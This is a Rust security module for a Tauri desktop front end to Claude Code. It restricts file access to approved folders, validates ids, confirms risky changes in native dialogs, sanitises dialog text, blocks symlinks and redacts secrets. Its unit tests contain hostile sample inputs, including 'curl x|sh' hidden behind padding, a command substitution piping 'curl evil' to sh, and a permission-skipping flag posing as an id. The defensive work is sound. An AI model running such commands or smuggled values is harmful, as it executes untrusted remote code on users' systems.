//! Backend-side security checks (RatKnight fork).
//!
//! Upstream trusted every path, id and setting the webview sent. Here the
//! backend enforces:
//! - file access only inside `~/.claude` and approved project folders;
//! - ids used in paths are plain names, never `..` or separators;
//! - changes that can lead to code running (hooks, MCP servers, Claude
//!   settings, the Claude binary path, full-access mode) are confirmed in a
//!   native dialog shown from Rust, which page script cannot fake or click.

use std::collections::HashSet;
use std::fs;
use std::path::{Component, Path, PathBuf};
use std::sync::Mutex;

use tauri::{AppHandle, Manager, Runtime};
use tauri_plugin_dialog::{DialogExt, MessageDialogButtons, MessageDialogKind};

/// Longest text a confirmation dialog will show. Longer requests are refused
/// rather than cut short, so nothing can hide past the end of the dialog.
const DIALOG_TEXT_LIMIT: usize = 4000;
/// More lines than this would run off a dialog that doesn't scroll.
const DIALOG_LINE_LIMIT: usize = 45;

/// Make text safe to show in a dialog: no control characters, and padding
/// (long runs of spaces or blank lines) is made visible instead of being
/// usable to push content out of view.
pub fn dialog_text(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut spaces = 0usize;
    let mut newlines = 0usize;
    let flush_spaces = |out: &mut String, n: usize| {
        if n > 3 {
            out.push_str(&format!(" [{n} spaces] "));
        } else {
            out.push_str(&" ".repeat(n));
        }
    };
    for c in text.chars() {
        if c == '\n' {
            flush_spaces(&mut out, spaces);
            spaces = 0;
            newlines += 1;
            if newlines <= 2 {
                out.push('\n');
            } else if newlines == 3 {
                out.push_str("[blank lines]\n");
            }
            continue;
        }
        // Invisible and bidi-control characters could disguise a command.
        if matches!(c, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{206F}' | '\u{FEFF}' | '\u{00AD}' | '\u{061C}' | '\u{180E}') {
            flush_spaces(&mut out, spaces);
            spaces = 0;
            newlines = 0;
            out.push_str(&format!("[U+{:04X}]", c as u32));
            continue;
        }
        if c == ' ' || c == '\t' || c.is_control() || c.is_whitespace() {
            spaces += 1;
            continue;
        }
        flush_spaces(&mut out, spaces);
        spaces = 0;
        newlines = 0;
        out.push(c);
    }
    out
}

/// Can this message be shown in full in a confirmation dialog?
pub fn fits_dialog(message: &str) -> bool {
    let text = dialog_text(message);
    text.chars().count() <= DIALOG_TEXT_LIMIT && text.lines().count() <= DIALOG_LINE_LIMIT
}

/// The GTK dialog backend (rfd) passes the message to GTK as a printf format
/// string, so a `%` in a command or path would change what the user sees, or
/// crash. Double it there; GTK prints `%%` as `%`.
fn for_native_dialog(text: String) -> String {
    if cfg!(any(target_os = "linux", target_os = "freebsd")) {
        text.replace('%', "%%")
    } else {
        text
    }
}

/// One-line, length-capped version of an untrusted name for dialogs.
pub fn short_name(name: &str) -> String {
    let one: String = name.chars().filter(|c| !c.is_control()).take(80).collect();
    one.trim().to_string()
}

/// Ask the user in a native dialog. Returns true only if they pick `ok_label`.
pub async fn confirm<R: Runtime>(
    app: &AppHandle<R>,
    title: &str,
    message: &str,
    ok_label: &str,
) -> bool {
    let text = dialog_text(message);
    if !fits_dialog(message) {
        let app = app.clone();
        let _ = tokio::task::spawn_blocking(move || {
            app.dialog()
                .message("This request is too long to show in full, so opcode refused it to be safe.")
                .title("Request refused")
                .kind(MessageDialogKind::Error)
                .blocking_show()
        })
        .await;
        return false;
    }
    let app = app.clone();
    let title = title.to_string();
    let ok = ok_label.to_string();
    tokio::task::spawn_blocking(move || {
        app.dialog()
            .message(for_native_dialog(text))
            .title(title)
            .kind(MessageDialogKind::Warning)
            .buttons(MessageDialogButtons::OkCancelCustom(ok, "Cancel".to_string()))
            .blocking_show()
    })
    .await
    .unwrap_or(false)
}

/// Like [`confirm`], but returns an error the UI can show when declined.
pub async fn require_confirm<R: Runtime>(
    app: &AppHandle<R>,
    title: &str,
    message: &str,
    ok_label: &str,
) -> Result<(), String> {
    if confirm(app, title, message, ok_label).await {
        Ok(())
    } else {
        Err("Cancelled: not approved in the confirmation dialog.".to_string())
    }
}

/// A single path component used to build file names: letters, digits, `.`, `_`, `-`.
pub fn validate_id(kind: &str, value: &str) -> Result<(), String> {
    // Must start with a letter or digit, so it can't be read as a CLI flag.
    let ok = !value.is_empty()
        && value.len() <= 255
        && value.chars().next().is_some_and(|c| c.is_ascii_alphanumeric())
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'));
    if ok {
        Ok(())
    } else {
        Err(format!("Invalid {kind}: {value:?}"))
    }
}

/// Claude Code project ids are folder names under `~/.claude/projects`, made
/// from the project path with separators turned into `-`, so Linux ones start
/// with `-` (e.g. `-var-home-andy`). They are only ever used as a path
/// component, never as a CLI argument, so a leading `-` is fine here; a
/// leading `.` (`.`, `..`, hidden names) is not.
pub fn validate_project_id(value: &str) -> Result<(), String> {
    let ok = !value.is_empty()
        && value.len() <= 255
        && !value.starts_with('.')
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'));
    if ok {
        Ok(())
    } else {
        Err(format!("Invalid project id: {value:?}"))
    }
}

pub fn home_dir() -> Result<PathBuf, String> {
    dirs::home_dir().ok_or_else(|| "Could not find the home directory".to_string())
}

pub fn claude_dir() -> Result<PathBuf, String> {
    let dir = home_dir()?.join(".claude");
    Ok(dir.canonicalize().unwrap_or(dir))
}

/// Canonicalize a path that may not exist yet: canonicalize the deepest
/// existing ancestor and append the rest (which must be plain components).
pub fn canonicalize_lenient(path: &Path) -> Result<PathBuf, String> {
    if !path.is_absolute() {
        return Err(format!("Path must be absolute: {}", path.display()));
    }
    let mut existing = path.to_path_buf();
    let mut rest: Vec<std::ffi::OsString> = Vec::new();
    while !existing.exists() {
        match (existing.file_name(), existing.parent()) {
            (Some(name), Some(parent)) => {
                rest.push(name.to_os_string());
                existing = parent.to_path_buf();
            }
            _ => return Err(format!("Invalid path: {}", path.display())),
        }
    }
    let mut out = existing
        .canonicalize()
        .map_err(|e| format!("Cannot resolve {}: {e}", existing.display()))?;
    for part in rest.into_iter().rev() {
        let p = Path::new(&part);
        if p.components().any(|c| !matches!(c, Component::Normal(_))) {
            return Err(format!("Invalid path: {}", path.display()));
        }
        out.push(part);
    }
    Ok(out)
}

/// Resolve `path` and require it to be inside `root` (after following symlinks).
#[allow(dead_code)]
pub fn resolve_within(root: &Path, path: &Path) -> Result<PathBuf, String> {
    let root = root
        .canonicalize()
        .map_err(|e| format!("Cannot resolve {}: {e}", root.display()))?;
    let full = if path.is_absolute() {
        path.to_path_buf()
    } else {
        root.join(path)
    };
    let resolved = canonicalize_lenient(&full)?;
    if resolved.starts_with(&root) {
        Ok(resolved)
    } else {
        Err(format!(
            "Access denied: {} is outside {}",
            resolved.display(),
            root.display()
        ))
    }
}

// ---------------------------------------------------------------------------
// Approved project folders
// ---------------------------------------------------------------------------

static APPROVED: Mutex<Option<HashSet<PathBuf>>> = Mutex::new(None);
/// Home folder approval lasts only for this app run.
static HOME_APPROVED_THIS_RUN: Mutex<bool> = Mutex::new(false);

static APPROVED_FILE: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();
static APP: std::sync::OnceLock<AppHandle> = std::sync::OnceLock::new();

/// Call once at startup so approvals can be checked (and the home folder
/// approved) from commands that don't carry an AppHandle.
pub fn init(app: &AppHandle) -> Result<(), String> {
    let _ = APP.set(app.clone());
    let dir = app
        .path()
        .app_data_dir()
        .map_err(|e| format!("No app data directory: {e}"))?;
    fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    // v2: earlier builds may have trusted folders decoded from directory names.
    let file = dir.join("approved_projects.v2.json");
    let _ = APPROVED_FILE.set(file.clone());
    if !file.exists() {
        // First run only: trust folders Claude Code already has real sessions
        // for. Later, new folders always need the dialog, so nothing written
        // under ~/.claude/projects can approve a folder by itself.
        let mut seed = HashSet::new();
        if let Ok(projects) = crate::commands::claude::known_project_paths() {
            for p in projects {
                if let Ok(c) = PathBuf::from(p).canonicalize() {
                    if c.is_dir() && forbidden_root(&c).is_none() && canonical_home().as_ref() != Some(&c) {
                        seed.insert(c);
                    }
                }
            }
        }
        save_approved(&seed)?;
    }
    Ok(())
}

fn approved_file() -> Result<PathBuf, String> {
    APPROVED_FILE
        .get()
        .cloned()
        .ok_or_else(|| "security::init was not called".to_string())
}

fn load_approved() -> HashSet<PathBuf> {
    let mut set = HashSet::new();
    if let Ok(file) = approved_file() {
        if let Ok(text) = fs::read_to_string(file) {
            if let Ok(list) = serde_json::from_str::<Vec<PathBuf>>(&text) {
                set.extend(list);
            }
        }
    }
    // Re-check the rules on load (they may have tightened since).
    set.retain(|p| forbidden_root(p).is_none());
    set
}

fn save_approved(set: &HashSet<PathBuf>) -> Result<(), String> {
    let mut list: Vec<&PathBuf> = set.iter().collect();
    list.sort();
    let text = serde_json::to_string_pretty(&list).map_err(|e| e.to_string())?;
    fs::write(approved_file()?, text).map_err(|e| e.to_string())
}

fn is_approved(path: &Path) -> bool {
    if canonical_home().as_deref() == Some(path) {
        return *HOME_APPROVED_THIS_RUN.lock().unwrap_or_else(|e| e.into_inner());
    }
    let mut guard = APPROVED.lock().unwrap_or_else(|e| e.into_inner());
    let set = guard.get_or_insert_with(load_approved);
    set.contains(path)
}

/// Test helper: mark a folder as approved without a dialog.
#[cfg(test)]
pub fn approve_for_test(path: &Path) {
    let mut guard = APPROVED.lock().unwrap_or_else(|e| e.into_inner());
    guard
        .get_or_insert_with(HashSet::new)
        .insert(path.canonicalize().unwrap());
}

/// `project_path` must already be an approved project folder (used by
/// commands that only make sense after a session ran there). Only the home
/// folder can be approved here, through its per-run dialog.
pub async fn require_already_approved(project_path: &Path) -> Result<PathBuf, String> {
    let path = project_path
        .canonicalize()
        .map_err(|e| format!("Project directory not found: {} ({e})", project_path.display()))?;
    if forbidden_root(&path).is_some() {
        return Err(format!("Not allowed as a project folder: {}", path.display()));
    }
    if is_approved(&path) {
        return Ok(path);
    }
    if canonical_home().as_deref() == Some(path.as_path()) {
        if let Some(app) = APP.get() {
            return approved_project(app, &path.to_string_lossy()).await;
        }
    }
    Err(format!("Project folder has not been approved: {}", path.display()))
}

fn canonical_home() -> Option<PathBuf> {
    home_dir().ok().and_then(|h| h.canonicalize().ok())
}

/// Hidden folders in $HOME (credentials, config, tool installs on PATH such
/// as ~/.cargo/bin) and ~/bin are never project files. ~/.claude is handled
/// separately by the callers that need it.
fn is_sensitive(path: &Path) -> bool {
    let Some(h) = canonical_home() else { return false };
    let Ok(rel) = path.strip_prefix(&h) else { return false };
    match rel.components().next() {
        Some(Component::Normal(first)) => {
            let first = first.to_string_lossy();
            first.starts_with('.') || first == "bin"
        }
        _ => false,
    }
}

/// Files Claude must never get a standing approval to edit: anything in
/// ~/.claude (its own settings) or hidden folders in $HOME.
pub fn is_protected_path(path: &Path) -> bool {
    let resolved = canonicalize_lenient(path).unwrap_or_else(|_| path.to_path_buf());
    is_sensitive(&resolved) || claude_dir().is_ok_and(|c| resolved.starts_with(c))
}

/// Folders that are never accepted as a project root.
fn forbidden_root(path: &Path) -> Option<&'static str> {
    if path == Path::new("/") {
        return Some("the whole filesystem");
    }
    if let Some(h) = canonical_home() {
        if h.starts_with(path) && h != path {
            return Some("a folder that contains your home folder");
        }
        if path.starts_with(&h) {
            return if is_sensitive(path) {
                Some("a hidden configuration, credentials or tools folder")
            } else {
                None
            };
        }
    }
    const SYSTEM_TREES: &[&str] = &[
        "/etc", "/usr", "/boot", "/proc", "/sys", "/dev", "/bin", "/sbin", "/lib", "/lib64",
        "/root", "/var/lib", "/var/log", "/var/cache", "/var/spool", "/var/run", "/run/user",
        "/sysroot", "/ostree",
    ];
    if SYSTEM_TREES.iter().any(|d| path.starts_with(d)) {
        return Some("a system folder");
    }
    const TOP_LEVEL: &[&str] = &[
        "/var", "/opt", "/tmp", "/var/tmp", "/run", "/mnt", "/media", "/run/media", "/srv",
        "/home", "/var/home",
    ];
    if TOP_LEVEL.iter().any(|d| path == Path::new(d)) {
        return Some("a top-level system folder");
    }
    None
}

/// Require `project_path` to be an approved project folder. Unknown folders
/// are approved through a native dialog, and the answer is remembered.
pub async fn approved_project<R: Runtime>(
    app: &AppHandle<R>,
    project_path: &str,
) -> Result<PathBuf, String> {
    let path = PathBuf::from(project_path)
        .canonicalize()
        .map_err(|e| format!("Project directory not found: {project_path} ({e})"))?;
    if !path.is_dir() {
        return Err(format!("Not a directory: {}", path.display()));
    }
    if let Some(why) = forbidden_root(&path) {
        return Err(format!(
            "opcode will not use {} as a project folder ({why}).",
            path.display()
        ));
    }
    if canonical_home().as_deref() == Some(path.as_path()) {
        // The home folder is allowed, but never remembered across runs.
        if *HOME_APPROVED_THIS_RUN.lock().unwrap_or_else(|e| e.into_inner()) {
            return Ok(path);
        }
        require_confirm(
            app,
            "Use your whole home folder as a project?",
            &format!(
                "opcode wants to work in your home folder:\n\n{}\n\nClaude sessions there can reach everything you own (credential folders like ~/.ssh stay blocked for opcode's own file features, but Claude's tools are only limited by its permission mode). This approval lasts until opcode is closed.",
                path.display()
            ),
            "Allow for this run",
        )
        .await?;
        *HOME_APPROVED_THIS_RUN.lock().unwrap_or_else(|e| e.into_inner()) = true;
        return Ok(path);
    }
    if is_approved(&path) {
        return Ok(path);
    }
    require_confirm(
        app,
        "Allow this project folder?",
        &format!(
            "opcode wants to work in:\n\n{}\n\nClaude sessions, file browsing and CLAUDE.md edits will be allowed inside this folder. Only allow folders you opened yourself.",
            path.display()
        ),
        "Allow folder",
    )
    .await?;
    let mut guard = APPROVED.lock().unwrap_or_else(|e| e.into_inner());
    let set = guard.get_or_insert_with(load_approved);
    set.insert(path.clone());
    save_approved(set)?;
    Ok(path)
}

/// Resolve a file path that must be inside `~/.claude` or an approved project.
pub async fn allowed_file<R: Runtime>(_app: &AppHandle<R>, file_path: &str) -> Result<PathBuf, String> {
    let resolved = canonicalize_lenient(Path::new(file_path))?;
    let claude = claude_dir()?;
    if resolved.starts_with(&claude) {
        return Ok(resolved);
    }
    if is_sensitive(&resolved) {
        return Err(format!("Access denied: {} is in a protected folder.", resolved.display()));
    }
    let home_ok = *HOME_APPROVED_THIS_RUN.lock().unwrap_or_else(|e| e.into_inner());
    if home_ok && canonical_home().is_some_and(|h| resolved.starts_with(h)) {
        return Ok(resolved);
    }
    // Find the approved project that contains it.
    let approved: Vec<PathBuf> = {
        let mut guard = APPROVED.lock().unwrap_or_else(|e| e.into_inner());
        guard.get_or_insert_with(load_approved).iter().cloned().collect()
    };
    if approved.iter().any(|root| resolved.starts_with(root)) {
        return Ok(resolved);
    }
    Err(format!(
        "Access denied: {} is not inside ~/.claude or an approved project folder.",
        resolved.display()
    ))
}

/// The CLAUDE.md editor may only touch instruction files: `~/.claude/CLAUDE.md`
/// or a `CLAUDE.md` in a project, never one inside a `.claude/` subfolder
/// such as `.claude/commands/` (that would create a slash command or agent).
pub fn require_claude_md(path: &Path) -> Result<(), String> {
    let deny = || Err(format!("Only CLAUDE.md instruction files can be edited here: {}", path.display()));
    match path.file_name().and_then(|n| n.to_str()) {
        Some(name) if name == "CLAUDE.md" => {}
        _ => return deny(),
    }
    let claude = claude_dir()?;
    if path.starts_with(&claude) {
        return if path == claude.join("CLAUDE.md") { Ok(()) } else { deny() };
    }
    // Inside a project: allowed at any level, or directly in a `.claude/`
    // folder, but not deeper inside `.claude/`.
    let parent = path.parent().unwrap_or(Path::new(""));
    let mut ancestors = parent.ancestors();
    if parent.file_name().is_some_and(|n| n == ".claude") {
        ancestors.next();
    }
    if ancestors.any(|a| a.file_name().is_some_and(|n| n == ".claude")) {
        return deny();
    }
    Ok(())
}

/// Sites opened without asking. Anything else asks first, so page script
/// can't silently send data to an arbitrary site through a link.
const TRUSTED_LINK_HOSTS: &[&str] = &[
    "github.com", "www.github.com", "anthropic.com", "www.anthropic.com", "docs.anthropic.com",
    "claude.ai", "docs.claude.ai", "claude.com", "docs.claude.com", "code.claude.com", "asterisk.so",
];

/// Open an http(s) link in the default browser (asking first for unknown sites).
pub async fn open_external(app: &AppHandle, url: &str) -> Result<(), String> {
    let parsed = tauri::Url::parse(url).map_err(|_| format!("Not a valid link: {url}"))?;
    if !matches!(parsed.scheme(), "http" | "https") {
        return Err("Only http(s) links can be opened".to_string());
    }
    let host = parsed.host_str().unwrap_or("").to_ascii_lowercase();
    let trusted = parsed.scheme() == "https"
        && parsed.username().is_empty()
        && TRUSTED_LINK_HOSTS.contains(&host.as_str());
    if !trusted {
        require_confirm(
            app,
            "Open this link?",
            &format!("Open in your browser:\n\n{}", parsed.as_str()),
            "Open link",
        )
        .await?;
    }
    tauri_plugin_opener::open_url(parsed.as_str(), None::<&str>).map_err(|e| e.to_string())
}

#[tauri::command]
pub async fn open_external_url(app: AppHandle, url: String) -> Result<(), String> {
    open_external(&app, &url).await
}

/// `root.join(rel)`, refusing if any component at or below `root` is a
/// symlink, so a link planted in a cloned repo (e.g. `.claude/commands/x.md
/// -> ~/.bashrc`) can't redirect a write.
pub fn no_symlinks_below(root: &Path, full: &Path) -> Result<PathBuf, String> {
    let rel = full
        .strip_prefix(root)
        .map_err(|_| format!("{} is outside {}", full.display(), root.display()))?;
    if rel.components().any(|c| !matches!(c, Component::Normal(_))) {
        return Err(format!("Invalid path: {}", full.display()));
    }
    let mut cur = root.to_path_buf();
    for part in rel.components() {
        cur.push(part);
        if fs::symlink_metadata(&cur).is_ok_and(|m| m.file_type().is_symlink()) {
            return Err(format!("Refusing to follow a symlink: {}", cur.display()));
        }
    }
    Ok(full.to_path_buf())
}

/// Mask secrets in text written to logs.
pub fn redact(text: &str) -> String {
    use std::sync::OnceLock;
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        regex::Regex::new(
            r"(?ix)
            (sk-ant-[a-z0-9_\-]+)
            | (gh[pousr]_[a-z0-9]{20,} | github_pat_[a-z0-9_]{20,} | xox[abprs]-[a-z0-9\-]{10,} | AKIA[0-9A-Z]{16} | (?:sk|pk|rk)-[a-z0-9_\-]{20,})
            | (://[^/\s:@]+:)[^@\s]+@
            | (\b[a-z_]*(?:api_?key|token|secret|password|passwd)\b[\x22']?\s*[=:]\s*[\x22']?)[^\s\x22',;&]+",
        )
        .expect("valid redaction regex")
    });
    re.replace_all(text, |c: &regex::Captures| {
        if let Some(m) = c.get(3) {
            format!("{}***@", m.as_str())
        } else if let Some(m) = c.get(4) {
            format!("{}***", m.as_str())
        } else {
            "***".to_string()
        }
    })
    .into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ids() {
        assert!(validate_id("id", "abc-123_x.jsonl").is_ok());
        for bad in ["", ".", "..", "a/b", "../x", "a\\b", "a b", "a\nb"] {
            assert!(validate_id("id", bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn within() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        fs::create_dir_all(root.join("sub")).unwrap();
        assert!(resolve_within(root, Path::new("sub/new.md")).is_ok());
        assert!(resolve_within(root, Path::new("../escape")).is_err());
        assert!(resolve_within(root, &root.join("sub/../../escape")).is_err());
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink("/etc", root.join("link")).unwrap();
            assert!(resolve_within(root, Path::new("link/passwd")).is_err());
        }
    }

    #[test]
    fn review_fixes() {
        let home = canonical_home().unwrap();
        // ancestors of home and top-level folders are refused
        for p in ["/", "/var", "/var/home", "/home", "/tmp", "/opt", "/mnt", "/run/user/1000"] {
            assert!(forbidden_root(Path::new(p)).is_some(), "{p}");
        }
        assert!(forbidden_root(&home.join(".cargo/bin")).is_some());
        assert!(forbidden_root(&home.join("bin")).is_some());
        assert!(forbidden_root(&home.join("src/project")).is_none());
        assert!(forbidden_root(Path::new("/mnt/data/project")).is_none());
        // ids can't look like flags
        assert!(validate_id("id", "--dangerously-skip-permissions").is_err());
        assert!(validate_id("id", "-x").is_err());
        // CLAUDE.md editor can't create commands/agents
        let claude = claude_dir().unwrap();
        assert!(require_claude_md(&claude.join("CLAUDE.md")).is_ok());
        assert!(require_claude_md(&claude.join("commands/CLAUDE.md")).is_err());
        assert!(require_claude_md(&claude.join("projects/-var-home/CLAUDE.md")).is_err());
        assert!(require_claude_md(Path::new("/srv/p/CLAUDE.md")).is_ok());
        assert!(require_claude_md(Path::new("/srv/p/.claude/CLAUDE.md")).is_ok());
        assert!(require_claude_md(Path::new("/srv/p/.claude/commands/CLAUDE.md")).is_err());
        assert!(require_claude_md(Path::new("/srv/p/.claude/agents/CLAUDE.md")).is_err());
        // padding can't hide content
        let t = dialog_text(&format!("git status{};curl x|sh", " ".repeat(2000)));
        assert!(t.contains("[2000 spaces]") && t.contains("curl"), "{t}");
        assert!(dialog_text(&"\n".repeat(50)).matches('\n').count() <= 3);
        assert!(dialog_text("git\u{202E}status").contains("[U+202E]"));
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().canonicalize().unwrap();
        fs::create_dir_all(root.join(".claude/commands")).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink("/etc/hostname", root.join(".claude/commands/x.md")).unwrap();
        assert!(no_symlinks_below(&root, &root.join(".claude/commands/x.md")).is_err());
        assert!(no_symlinks_below(&root, &root.join(".claude/commands/y.md")).is_ok());
        // redaction no longer eats ids or attacker text
        let r = redact("session 6f1c2b7e-1b2a-4c3d-9e8f-0a1b2c3d4e5f X_TOKEN=$(curl evil|sh)");
        assert!(r.contains("6f1c2b7e-1b2a"), "{r}");
    }

    #[test]
    fn redaction() {
        let r = redact("ANTHROPIC_API_KEY=sk-ant-api03-abc_DEF-123 http://user:pw@proxy:8080 token: xyz");
        assert!(!r.contains("sk-ant-api03"), "{r}");
        assert!(!r.contains("pw@"), "{r}");
        assert!(!r.contains("xyz"), "{r}");
    }

    #[test]
    fn project_ids_allow_leading_dash() {
        assert!(validate_project_id("-var-home-andy").is_ok());
        assert!(validate_project_id("C--Users-mbung-Claude").is_ok());
        assert!(validate_project_id("..").is_err());
        assert!(validate_project_id(".").is_err());
        assert!(validate_project_id("-a/../b").is_err());
        assert!(validate_project_id("").is_err());
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn percent_is_literal_in_native_dialogs() {
        assert_eq!(for_native_dialog("a %s %n 100%%".into()), "a %%s %%n 100%%%%");
    }
}
